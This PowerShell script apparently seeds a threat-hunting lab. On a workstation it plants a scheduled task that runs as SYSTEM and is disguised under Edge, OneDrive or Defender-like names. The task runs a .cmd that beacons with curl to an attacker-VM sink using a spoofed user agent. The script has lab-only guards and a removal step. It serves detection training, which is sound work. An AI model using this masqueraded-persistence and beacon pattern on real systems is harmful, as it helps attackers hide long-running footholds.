<#
.SYNOPSIS
    L3-01: plant (and later remove) the training data for the three hunts of chapter section 3 :
    a masqueraded scheduled task on WS02 that runs a .cmd every N minutes and sends one HTTPS GET to a lab sink,
    plus one legitimate admin task on WS01 as noise.

.DESCRIPTION
    !!! ISOLATED LAB ONLY (corp.internal, chapter L1-03). Refuses to run anywhere else. !!!

    This is NOT an implant. The .cmd file has no payload and executes nothing it receives: it sleeps a random
    0-119 s (ping to 127.0.0.1) and sends one GET with curl.exe to a name under the reserved .test TLD
    (l301lab.test, RFC 6761) that resolves only through DC01 to the attacker VM 10.10.99.5, where
    L2-05-lab-sink.py (https mode) answers with a fixed-size "no task" JSON and discards everything.
    Before planting, the script resolves the name through DC01 and refuses if it is not in 10.10.99.0/24.

    Actions
      DnsZone  DC01, CORP\t0.admin   zone l301lab.test with A record cdn-sync (TTL 60 s) -> 10.10.99.5
      Noise    WS01, it.admin, elev. \CORP-IT\Weekly-Disk-Analysis : defrag.exe C: /A, Sundays 02:00, SYSTEM
      Plant    WS02, it.admin, elev. masqueraded task (SYSTEM, every N minutes) + .cmd in ProgramData
      Reveal   any                   print the ground truth recorded on this host
      Remove   any                   delete only what this script created on this host (recorded in the state file)

    -Blind (with Plant): the task name, folder and interval are picked at random from three variants and
    NOT printed. Ground truth goes to C:\ProgramData\L301Seed\truth.json, readable by Administrators and SYSTEM
    only. Read it with -Action Reveal after the hunt.

    Snapshot first: pre_L301_<date> with L1-03-pve-snapshots.sh. The task beacons until removed.

.EXAMPLE
    # DC01
    .\L3-01-Invoke-HuntSeed.ps1 -Action DnsZone
    # WS01 (elevated), Tuesday
    .\L3-01-Invoke-HuntSeed.ps1 -Action Noise
    # WS02 (elevated), Wednesday
    .\L3-01-Invoke-HuntSeed.ps1 -Action Plant            # or -Plant -Blind, run by a colleague
    # after the hunts, on each host
    .\L3-01-Invoke-HuntSeed.ps1 -Action Reveal
    .\L3-01-Invoke-HuntSeed.ps1 -Action Remove

.NOTES
    Chapter L3-01, section 3.2.3. Windows PowerShell 5.1. Not executed in the writing environment.
    Kali side: L2-05-lab-sink.py https with a certificate for the planted name (chapter section 3.2.3).
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory)][ValidateSet('DnsZone', 'Noise', 'Plant', 'Reveal', 'Remove')][string]$Action,
    [switch]$Blind,
    [switch]$AllowAnyHost
)

Set-StrictMode -Version 2.0
$ErrorActionPreference = 'Stop'

$Domain   = 'corp.internal'
$Zone     = 'l301lab.test'
$Sink     = '10.10.99.5'
$Dns      = '10.10.10.10'
$StateDir = 'C:\ProgramData\L301Seed'
$Truth    = Join-Path $StateDir 'truth.json'

$Variants = @(
    @{ Task = '\MicrosoftEdgeUpdateTaskMachineHealth'; Dir = 'C:\ProgramData\Microsoft\EdgeUpdate\Health'; File = 'edgehealth.cmd'; Minutes = 15; Name = 'cdn-sync' },
    @{ Task = '\OneDriveSyncDiagnostics';             Dir = 'C:\ProgramData\OneDriveDiag';                File = 'diag.cmd';       Minutes = 10; Name = 'cdn-sync' },
    @{ Task = '\Windows Defender Health Monitor';     Dir = 'C:\ProgramData\WinDefHealth';                File = 'mon.cmd';        Minutes = 20; Name = 'cdn-sync' }
)
# All variants use the same sink name so the single certificate of chapter section 3.2.3 (CN cdn-sync.l301lab.test) fits.

function Assert-Lab([string]$ExpectedHost) {
    $cs = Get-CimInstance Win32_ComputerSystem
    if ($cs.Domain -ne $Domain) { throw "Refusing: this host is in '$($cs.Domain)', not $Domain. LAB ONLY." }
    if (-not $AllowAnyHost -and $ExpectedHost -and $env:COMPUTERNAME -ne $ExpectedHost) {
        throw "Refusing: action expects $ExpectedHost, this is $env:COMPUTERNAME (use -AllowAnyHost to override)."
    }
}

function Assert-Elevated {
    $p = [Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
    if (-not $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) { throw 'Run elevated.' }
}

function Save-State($obj) {
    if (-not (Test-Path $StateDir)) {
        New-Item -ItemType Directory -Path $StateDir | Out-Null
        & icacls.exe $StateDir /inheritance:r /grant:r 'BUILTIN\Administrators:(OI)(CI)F' 'NT AUTHORITY\SYSTEM:(OI)(CI)F' | Out-Null
    }
    $all = @()
    if (Test-Path $Truth) { $all = @(Get-Content $Truth -Raw | ConvertFrom-Json) }
    $all += $obj
    ConvertTo-Json -InputObject @($all) -Depth 4 | Set-Content -Path $Truth -Encoding UTF8
}

function Get-State {
    if (-not (Test-Path $Truth)) { return @() }
    return @(Get-Content $Truth -Raw | ConvertFrom-Json)
}

switch ($Action) {

    'DnsZone' {
        Assert-Lab 'DC01'
        Import-Module DnsServer
        if (-not (Get-DnsServerZone -Name $Zone -ErrorAction SilentlyContinue)) {
            Add-DnsServerPrimaryZone -Name $Zone -ReplicationScope Domain
        }
        foreach ($n in @($Variants | ForEach-Object { $_.Name } | Sort-Object -Unique)) {
            if (-not (Get-DnsServerResourceRecord -ZoneName $Zone -Name $n -RRType A -ErrorAction SilentlyContinue)) {
                Add-DnsServerResourceRecordA -ZoneName $Zone -Name $n -IPv4Address $Sink -TimeToLive ([TimeSpan]::FromSeconds(60))
            }
        }
        Save-State ([pscustomobject]@{ Action = 'DnsZone'; Host = $env:COMPUTERNAME; Utc = (Get-Date).ToUniversalTime().ToString('s') + 'Z'; Zone = $Zone })
        Get-DnsServerResourceRecord -ZoneName $Zone -RRType A | Format-Table HostName, TimeToLive, @{n = 'IP'; e = { $_.RecordData.IPv4Address } } -AutoSize
        Write-Host "Check from WS02: Resolve-DnsName cdn-sync.$Zone -Server $Dns   (expect $Sink)"
    }

    'Noise' {
        Assert-Lab 'WS01'; Assert-Elevated
        $tn = '\CORP-IT\Weekly-Disk-Analysis'
        & schtasks.exe /create /tn $tn /tr 'C:\Windows\System32\defrag.exe C: /A' /sc weekly /d SUN /st 02:00 /ru SYSTEM /f | Out-Host
        if ($LASTEXITCODE -ne 0) { throw "schtasks failed ($LASTEXITCODE)" }
        Save-State ([pscustomobject]@{ Action = 'Noise'; Host = $env:COMPUTERNAME; Utc = (Get-Date).ToUniversalTime().ToString('s') + 'Z'; Task = $tn; Note = 'legitimate admin change, CHG-2027-022' })
        Write-Host "Noise task created: $tn (record it as change CHG-2027-022 in the lab log)"
    }

    'Plant' {
        Assert-Lab 'WS02'; Assert-Elevated
        if ($Blind) { $v = $Variants[(Get-Random -Minimum 0 -Maximum $Variants.Count)] } else { $v = $Variants[0] }
        $fqdn = "$($v.Name).$Zone"

        # guard: the name must resolve through DC01 into the attacker segment
        $ip = (Resolve-DnsName -Name $fqdn -Server $Dns -Type A -DnsOnly -ErrorAction Stop | Where-Object { $_.Type -eq 'A' } | Select-Object -First 1).IPAddress
        if ($ip -notmatch '^10\.10\.99\.\d{1,3}$') { throw "Refusing: $fqdn resolves to '$ip', not 10.10.99.0/24." }
        if (-not (Test-Path "$env:SystemRoot\System32\curl.exe")) { throw 'curl.exe not found in System32.' }

        New-Item -ItemType Directory -Force -Path $v.Dir | Out-Null
        $cmdPath = Join-Path $v.Dir $v.File
        # batch syntax: %% is a literal % inside a .cmd file; ping -n N waits about N-1 seconds
        $body = @(
            '@echo off'
            'set /a d=%random% %% 120 + 1'
            'ping -n %d% 127.0.0.1 >nul'
            "curl.exe -sk -A ""Microsoft-Delivery-Optimization/10.0"" -o nul --max-time 15 https://$fqdn/v1/poll?id=%COMPUTERNAME%"
        )
        Set-Content -Path $cmdPath -Value $body -Encoding ASCII

        $start = (Get-Date).AddMinutes(1)
        $start = $start.AddMinutes(($v.Minutes - ($start.Minute % $v.Minutes)) % $v.Minutes)
        $st = $start.ToString('HH:mm')
        & schtasks.exe /create /tn $v.Task /tr $cmdPath /sc minute /mo $v.Minutes /st $st /ru SYSTEM /rl HIGHEST /f | Out-Null
        if ($LASTEXITCODE -ne 0) { throw "schtasks failed ($LASTEXITCODE)" }

        Save-State ([pscustomobject]@{
            Action = 'Plant'; Host = $env:COMPUTERNAME; Utc = (Get-Date).ToUniversalTime().ToString('s') + 'Z'
            Task = $v.Task; Dir = $v.Dir; File = $cmdPath; Minutes = $v.Minutes; Fqdn = $fqdn; Sink = $ip; Blind = [bool]$Blind
            Attack = 'T1053.005, T1036.004, T1059.003, T1071.001, T1573 (ATT&CK v20.1)'
        })
        if ($Blind) {
            Write-Host 'Planted (blind). Ground truth sealed in C:\ProgramData\L301Seed\truth.json. Do not read it before the hunt.'
        } else {
            Write-Host "Planted $($v.Task) -> $cmdPath, every $($v.Minutes) min from $st local time, beacon to $fqdn ($ip)."
        }
        Write-Host 'Make sure L2-05-lab-sink.py https runs on Kali with a certificate for this name.'
    }

    'Reveal' {
        $s = Get-State
        if (-not $s) { Write-Host "No ground truth recorded on $env:COMPUTERNAME."; break }
        $s | Format-List
    }

    'Remove' {
        Assert-Lab $null
        foreach ($e in Get-State) {
            switch ($e.Action) {
                'Plant' {
                    & schtasks.exe /delete /tn $e.Task /f 2>&1 | Out-Host
                    if (Test-Path $e.Dir) { Remove-Item -LiteralPath $e.Dir -Recurse -Force }
                    $parent = Split-Path $e.Dir -Parent
                    if ($parent -like 'C:\ProgramData\Microsoft\EdgeUpdate' -and (Test-Path $parent) -and -not (Get-ChildItem $parent -Force)) {
                        Remove-Item -LiteralPath $parent -Force   # only if we left it empty
                    }
                }
                'Noise' { & schtasks.exe /delete /tn $e.Task /f 2>&1 | Out-Host }
                'DnsZone' {
                    Import-Module DnsServer
                    Remove-DnsServerZone -Name $e.Zone -Force -ErrorAction SilentlyContinue
                    Clear-DnsServerCache -Force
                }
            }
        }
        if (Test-Path $StateDir) { Remove-Item -LiteralPath $StateDir -Recurse -Force }
        Write-Host "Removed everything this script recorded on $env:COMPUTERNAME."
    }
}
